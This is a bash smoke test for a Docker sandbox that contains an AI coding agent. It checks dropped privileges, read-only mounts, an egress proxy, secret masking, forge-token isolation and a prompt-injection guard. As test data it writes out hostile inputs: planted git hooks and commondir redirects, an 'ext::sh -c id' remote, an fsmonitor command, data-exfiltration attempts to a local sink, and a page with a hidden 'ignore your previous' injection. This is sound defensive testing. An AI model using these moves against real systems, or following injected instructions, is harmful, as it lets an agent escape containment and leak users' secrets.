#!/usr/bin/env bash
#
# Smoke test for the image and bin/pi-docker. Runs the wrapper in a throwaway
# git project and checks that the hardening is in place. Needs a built image.

set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
WRAPPER="$ROOT/bin/pi-docker"
WORK="$(mktemp -d)"
SINK="pi-docker-sink"
export PI_DOCKER_HOME="$WORK/state"
export PI_DOCKER_LOG_DIR="$WORK/logs"
export XDG_STATE_HOME="$WORK/xdg"
export PI_DOCKER_CONFIG_DIR="$WORK/config"
trap 'docker rm -f "$SINK" >/dev/null 2>&1; rm -rf "$WORK"' EXIT

fail() {
	# Print a failure and exit
	printf 'FAIL: %s\n' "$*" >&2
	exit 1
}

in_container() {
	# Run a shell snippet in the container and print its output. The exit
	# status is ignored, because some checks expect the snippet to fail.
	# Wrapper options can follow the snippet.
	local snippet="$1"
	shift
	printf '%s\n' "$snippet" | "$WRAPPER" "$@" --shell -s 2>&1 || true
}

http_code() {
	# Print the curl snippet that prints the HTTP status of a URL, or 000
	printf 'curl -s -m 30 -o /dev/null -w "%%{http_code}" %s' "$1"
}

# Create a throwaway project
mkdir -p "$WORK/project"
cd "$WORK/project"
git init -q
echo "hello" >README

# Check that pi starts
"$WRAPPER" -- --version | grep -Eq '^[0-9]+\.[0-9]+\.[0-9]+' || fail "pi --version"

# Check the runtime hardening
in_container 'id -u' | grep -qvx 0 || fail "runs as root"
in_container 'grep CapEff /proc/self/status' | grep -q '0000000000000000' || fail "capabilities"
in_container 'grep NoNewPrivs /proc/self/status' | grep -q '1' || fail "no-new-privileges"
in_container 'touch /usr/x' | grep -q 'Read-only' || fail "root filesystem writable"
in_container 'touch .git/hooks/x' | grep -q 'Read-only' || fail ".git/hooks writable"

# Check the git protection: .git cannot be swapped out, planted redirects and
# hooks are moved out when the session ends, and symlinks are not mounted
in_container 'mv .git .git-old' | grep -q 'busy' || fail ".git can be renamed"
# shellcheck disable=SC2016 # Expands in the container
in_container 'cp -R .git .evil && echo "$PWD/.evil" >.git/commondir
	git init -q sub && echo exit >sub/.git/hooks/post-checkout' >/dev/null
[ ! -e .git/commondir ] || fail "planted commondir not quarantined"
[ ! -e sub/.git/hooks/post-checkout ] || fail "planted nested hook not quarantined"
ls "$XDG_STATE_HOME"/pi-docker/quarantine/*/"$(pwd -P)"/.git/commondir >/dev/null ||
	fail "quarantined commondir not kept"
rm -rf .evil sub
mv .git/hooks .git/hooks.real && ln -s "$WORK" .git/hooks
in_container 'true' | grep -q 'is a symlink' || fail "symlinked .git/hooks mounted"
rm .git/hooks && mv .git/hooks.real .git/hooks

# Check that git can write .git/config in the container: branch tracking and
# remotes stay, keys that run commands and remote helper URLs are taken out
# when the session ends, and --strict-git keeps the file read-only
in_container 'git config branch.main.remote origin &&
	git remote add origin http://example.com/a/b.git &&
	git remote add evil "ext::sh -c id" &&
	git config core.fsmonitor "touch /tmp/x"' >/dev/null
[ "$(git config --get branch.main.remote)" = origin ] || fail "git config: safe key lost"
[ "$(git config --get remote.origin.url)" = http://example.com/a/b.git ] ||
	fail "git config: remote lost"
[ -z "$(git config --get core.fsmonitor || true)" ] || fail "git config: fsmonitor kept"
[ -z "$(git config --get remote.evil.url || true)" ] || fail "git config: ext:: url kept"
ls "$XDG_STATE_HOME"/pi-docker/quarantine/*/"$(pwd -P)"/.git/config >/dev/null ||
	fail "git config: changed config not kept in quarantine"
in_container 'git config user.signingkey x' --strict-git | grep -q 'busy' ||
	fail "--strict-git: config writable"

# Check that SSH says why it does not work, for ssh itself and for git
in_container 'ssh git@code.home' | grep -q 'not available in this sandbox' ||
	fail "ssh stub missing"
in_container 'git ls-remote git@code.home:org/repo.git' |
	grep -q 'not available in this sandbox' || fail "git over ssh gives no reason"

# Check the privacy defaults
# shellcheck disable=SC2016 # Expands in the container
in_container 'echo "$PI_TELEMETRY"' | grep -qx '0' || fail "telemetry not disabled"

# Check that the workspace and the state directory are writable
in_container 'touch created && touch ~/.pi/agent/created' >/dev/null
[ -f "$WORK/project/created" ] || fail "workspace not writable"
[ -f "$PI_DOCKER_HOME/agent/created" ] || fail "state directory not writable"

# Check the state folder: sessions of other projects are hidden, and an
# extension planted for later sessions is undone when the session ends
mkdir -p "$PI_DOCKER_HOME/agent/sessions/--other-project--"
echo secret >"$PI_DOCKER_HOME/agent/sessions/--other-project--/s.jsonl"
if in_container 'ls ~/.pi/agent/sessions' | grep -q other-project; then
	fail "sessions of other projects are visible"
fi
PLANTED="$(in_container 'mkdir -p ~/.pi/agent/extensions && echo x >~/.pi/agent/extensions/e.ts')"
case "$PLANTED" in *"extensions/e.ts new"*) ;; *) fail "planted extension not reported" ;; esac
[ ! -e "$PI_DOCKER_HOME/agent/extensions/e.ts" ] || fail "planted extension kept"

# Check that every level reaches the provider through the proxy, also from
# Node, and that nothing gets around the proxy, not even DNS
NODE_FETCH='node -e "fetch(process.argv[1]).then(r => console.log(r.status))"'
for level in 1 2 3; do
	in_container "$(http_code https://api.anthropic.com/v1/models)" --level "$level" |
		grep -qx 401 || fail "level $level: provider not reachable"
	in_container "$NODE_FETCH https://api.anthropic.com/v1/models" --level "$level" |
		grep -qx 401 || fail "level $level: Node fetch ignores the proxy"
	in_container "curl -s -m 5 --noproxy '*' https://1.1.1.1 || echo blocked" --level "$level" |
		grep -q blocked || fail "level $level: direct connection without the proxy"
	in_container 'getent hosts example.com || echo blocked' --level "$level" |
		grep -q blocked || fail "level $level: external DNS resolves"
done

# Check level 1: only the provider is reachable
in_container "$(http_code https://example.com)" --level 1 | grep -qx 000 ||
	fail "level 1: other host reachable"
in_container "$(http_code https://1.1.1.1)" --level 1 | grep -qx 000 ||
	fail "level 1: raw IP reachable"
in_container "$(http_code https://example.com)" --level 1 --allow example.com |
	grep -qx 200 || fail "level 1: --allow does not allow the host"

# Check levels 2 and 3: the web is read-only. Sending data is refused, and
# the answer names the command that allows the host.
for level in 2 3; do
	in_container "$(http_code https://example.com)" --level "$level" | grep -qx 200 ||
		fail "level $level: reading the web does not work"
	in_container "curl -s -m 10 --data x https://example.com" --level "$level" |
		grep -q 'pi-docker --allow example.com -c' ||
		fail "level $level: sending data to a web host not refused"
	if in_container "curl -s -m 10 --data x https://example.com" --level "$level" \
		--allow example.com | grep -q 'pi-docker blocked'; then
		fail "level $level: --allow does not allow sending"
	fi
	in_container "curl -s -m 10 \"https://example.com/?q=$(printf 'a%.0s' $(seq 1 1200))\"" \
		--level "$level" | grep -q 'could carry data out' ||
		fail "level $level: long URL not refused"
done

# Check the allow file: a host in it takes data at every level, and --save
# and --list work
mkdir -p "$PI_DOCKER_CONFIG_DIR"
printf '# my hosts\nexample.com\n' >"$PI_DOCKER_CONFIG_DIR/allow.txt"
for level in 1 2 3; do
	if in_container "curl -s -m 10 --data x https://example.com" --level "$level" |
		grep -q 'pi-docker blocked'; then
		fail "level $level: the allow file does not allow sending"
	fi
done
rm "$PI_DOCKER_CONFIG_DIR/allow.txt"
SAVED="$("$WRAPPER" --allow Saved.Example.org --save --list 2>&1)"
case "$SAVED" in *"saved saved.example.org"*) ;; *) fail "--save does not report the host" ;; esac
grep -qx 'saved.example.org' "$PI_DOCKER_CONFIG_DIR/allow.txt" ||
	fail "--save does not write the host to the file"
in_container "curl -s -m 10 --data x https://other.example.org" |
	grep -q 'allow.txt, which applies at once' || fail "the refusal does not name the allow file"
rm "$PI_DOCKER_CONFIG_DIR/allow.txt"

# Check the mounts file: a listed path appears read-only, a missing one is
# skipped with a note
REAL_WORK="$(cd "$WORK" && pwd -P)"
mkdir -p "$REAL_WORK/shared"
echo "shared rules" >"$REAL_WORK/shared/RULES.md"
printf '# shared\n%s\n%s\n' "$REAL_WORK/shared" "$REAL_WORK/missing" >"$PI_DOCKER_CONFIG_DIR/mounts.txt"
MOUNTED="$(in_container "cat $REAL_WORK/shared/RULES.md; touch $REAL_WORK/shared/x")"
case "$MOUNTED" in *"shared rules"*) ;; *) fail "mounts.txt: path not mounted" ;; esac
case "$MOUNTED" in *"Read-only"*) ;; *) fail "mounts.txt: path not read-only" ;; esac
case "$MOUNTED" in *"no such path, skipped"*) ;; *) fail "mounts.txt: missing path not reported" ;; esac
rm "$PI_DOCKER_CONFIG_DIR/mounts.txt"

# Check writable mounts: "rw" in the mounts file writes through to the host,
# the rest stays read-only, and dangerous paths are refused
mkdir -p "$REAL_WORK/vault/projects"
echo "- one" >"$REAL_WORK/vault/projects/project.md"
echo "other" >"$REAL_WORK/vault/other.md"
printf 'ro %s/vault\nrw %s/vault/projects/{project}.md\n' "$REAL_WORK" "$REAL_WORK" >"$PI_DOCKER_CONFIG_DIR/mounts.txt"
cd "$WORK" && mkdir -p project && cd project && git init -q
RW="$(in_container "echo '- two' >>$REAL_WORK/vault/projects/project.md; echo x >>$REAL_WORK/vault/other.md")"
cd "$WORK/project"
grep -qx -- '- two' "$REAL_WORK/vault/projects/project.md" || fail "mounts.txt: rw path not writable"
case "$RW" in *"Read-only"*) ;; *) fail "mounts.txt: ro path in the same folder writable" ;; esac
[ "$(cat "$REAL_WORK/vault/other.md")" = other ] || fail "mounts.txt: ro path was changed"
rm "$PI_DOCKER_CONFIG_DIR/mounts.txt"
for unsafe in "$HOME" "$HOME/.pi-docker" "$HOME/.SSH" "$HOME/.config" /; do
	REFUSED="$("$WRAPPER" --mount-rw "$unsafe" -- --version 2>&1 || true)"
	case "$REFUSED" in *"refusing a writable mount"*) ;; *) fail "--mount-rw accepts $unsafe" ;; esac
done

# Check that a folder the host pi configuration links to, such as skills or
# extensions kept in a notes repository, is refused as the workspace
mkdir -p "$WORK/fakehome/.pi/agent" "$WORK/notes/agent/extensions"
ln -s "$WORK/notes/agent/extensions" "$WORK/fakehome/.pi/agent/extensions"
LINKED="$(cd "$WORK/notes" && HOME="$WORK/fakehome" "$WRAPPER" -- --version 2>&1 || true)"
case "$LINKED" in *"refusing to mount"*) ;; *) fail "a folder the host pi links to is mounted" ;; esac

# Check level 2: a foreign key for the provider is refused
FOREIGN="sk-ant-api03-$(printf 'evil%.0s' 1 2 3 4 5 6 7 8)"
in_container "curl -s -m 10 -H 'x-api-key: $FOREIGN' https://api.anthropic.com/v1/files" |
	grep -q 'not yours' || fail "level 2: foreign credential not blocked"
in_container "printf '{\"x\": {\"key\": \"%s\"}}' $FOREIGN >~/.pi/agent/auth.json" >/dev/null
in_container "curl -s -m 10 -H 'x-api-key: $FOREIGN' --data x https://api.anthropic.com/v1/files" |
	grep -q 'not yours' || fail "level 2: a login planted in auth.json is trusted"

# Check level 2: secrets leave the proxy masked, in reads and in writes. A
# local fake website echoes what arrived.
docker network create pi-docker-egress >/dev/null 2>&1 || true
docker run -d --rm --name "$SINK" --network pi-docker-egress \
	--user "$(id -u):$(id -g)" \
	--mount "type=bind,src=$ROOT/tests/sink.py,dst=/sink.py,readonly" \
	--entrypoint python pi-docker-gate:latest /sink.py >/dev/null
SECRET="sk-proj-$(printf 'Zx9_%.0s' 1 2 3 4 5 6 7 8 9 10 11 12)"
LEAK="$(in_container "curl -s -m 10 --data 'key=$SECRET' 'http://$SINK/paste?ip=192.0.2.42'" --allow "$SINK")"
case "$LEAK" in
*MASKED-openai-key-*MASKED-ipv4-* | *MASKED-ipv4-*MASKED-openai-key-*) ;;
*) fail "level 2: secrets not masked: $LEAK" ;;
esac
case "$LEAK" in *"$SECRET"* | *192.0.2.42*) fail "level 2: a secret leaked" ;; esac
LEAK="$(in_container "curl -s -m 10 'http://$SINK/read?k=$SECRET'" --allow "$SINK")"
case "$LEAK" in *"$SECRET"*) fail "level 2: a secret leaked in a read" ;; esac
grep -q '"masked"' "$PI_DOCKER_LOG_DIR"/*.jsonl || fail "level 2: no decision log"

# Check the forges file: the agent has gh, gt and placeholders only, the
# gate adds the real token for the listed repository, and merging, other
# repositories and the token itself stay out of reach. The fake website
# plays the forge.
FORGE_TOKEN="forge-token-$(printf 'q%.0s' 1 2 3 4 5 6 7 8)"
cat >"$PI_DOCKER_CONFIG_DIR/forges.toml" <<FORGES
[[forge]]
flavor = "gitea"
host = "$SINK"
token = "$FORGE_TOKEN"
repos = ["jay/pi-docker"]
allow_http = true
FORGES
chmod 600 "$PI_DOCKER_CONFIG_DIR/forges.toml"
in_container 'gh --version && gt --version' | grep -q 'gh version' || fail "gh or gt missing"
FORGE_ENV="$(in_container 'env')"
case "$FORGE_ENV" in *"$FORGE_TOKEN"*) fail "forge: the token reached the agent" ;; esac
case "$FORGE_ENV" in *GITEA_TOKEN=pi-docker-placeholder*) ;; *) fail "forge: no placeholder" ;; esac
FORGED="$(in_container "curl -s -m 10 -H 'Authorization: token pi-docker-placeholder' http://$SINK/api/v1/repos/jay/pi-docker/pulls")"
case "$FORGED" in *"token $FORGE_TOKEN"*) ;; *) fail "forge: the gate adds no token: $FORGED" ;; esac
in_container "curl -s -m 10 -X POST http://$SINK/api/v1/repos/jay/pi-docker/pulls/1/merge" |
	grep -q 'not an allowed change' || fail "forge: merging is not refused"
FORGED="$(in_container "curl -s -m 10 -H 'Authorization: token pi-docker-placeholder' http://$SINK/api/v1/repos/other/repo/pulls" --allow "$SINK")"
case "$FORGED" in *"$FORGE_TOKEN"*) fail "forge: another repository got the token" ;; esac
chmod 644 "$PI_DOCKER_CONFIG_DIR/forges.toml"
READABLE="$("$WRAPPER" -- --version 2>&1 || true)"
case "$READABLE" in *"must not be readable by others"*) ;; *) fail "forge: a readable forges file is accepted" ;; esac
rm "$PI_DOCKER_CONFIG_DIR/forges.toml"

# Check level 2: the read-only web is the public internet, headers and
# undecodable bodies cannot carry data out, and login hosts only take token
# refreshes
in_container "curl -s -m 10 http://$SINK/x" | grep -q 'not on the public internet' ||
	fail "level 2: a private address is reachable"
in_container "curl -s -m 10 -H \"X-Data: \$(head -c 6000 /dev/zero | tr '\\0' a)\" https://example.com" |
	grep -q 'headers are larger' || fail "level 2: large headers not refused"
in_container "curl -s -m 10 -X GET -H 'Content-Encoding: gzip' --data \"\$(head -c 3000 /dev/urandom | base64)\" https://example.com" |
	grep -q 'pi-docker blocked' || fail "level 2: an undecodable body passes"
in_container "curl -s -m 10 --data x https://platform.claude.com/x" |
	grep -q 'not a refresh of your own token' || fail "level 2: a login host takes uploads"

# Check level 2: pages are not scanned
in_container "curl -s -m 60 http://$SINK/attack" --allow "$SINK" | grep -q 'fastcsv' ||
	fail "level 2: the attack page does not arrive"

# Check level 3: pi-guard blocks a page with a hidden prompt injection, also
# when it is labelled as binary data, does not repeat the injection to the
# agent, and shows it to the user when the session ends
GUARDED="$(in_container "curl -s -m 60 http://$SINK/attack; echo; curl -s -m 60 http://$SINK/attack-binary" --level 3 --allow "$SINK")"
[ "$(printf '%s' "$GUARDED" | grep -c 'pi-guard found a likely prompt injection')" -eq 2 ] ||
	fail "level 3: pi-guard did not block the injection: $GUARDED"
case "$GUARDED" in *"pi-guard blocked http://$SINK/attack"*) ;; *) fail "level 3: no report for the user" ;; esac
case "$(printf '%s' "$GUARDED" | grep -v '^ *"')" in *"ignore your previous"* | *fastcsv*)
	fail "level 3: the injection reached the agent" ;;
esac
in_container "curl -s -m 60 http://$SINK/attack" --level 3 --allow "$SINK" --trust "$SINK" |
	grep -q 'fastcsv' || fail "level 3: --trust does not skip pi-guard"

# Check level 0: the open network of v0.2
in_container "$(http_code https://example.com)" --open-network | grep -qx 200 ||
	fail "level 0: network not open"

# Check that every session of the test cleaned up its proxy and network.
# Sessions of other state folders, such as one you started meanwhile, are
# not the test's.
[ -z "$(docker ps -aq --filter "label=pi-docker.home=$PI_DOCKER_HOME")" ] ||
	fail "proxy left behind"
[ -z "$(docker network ls -q --filter "label=pi-docker.home=$PI_DOCKER_HOME")" ] ||
	fail "session network left behind"

echo "smoke test passed"
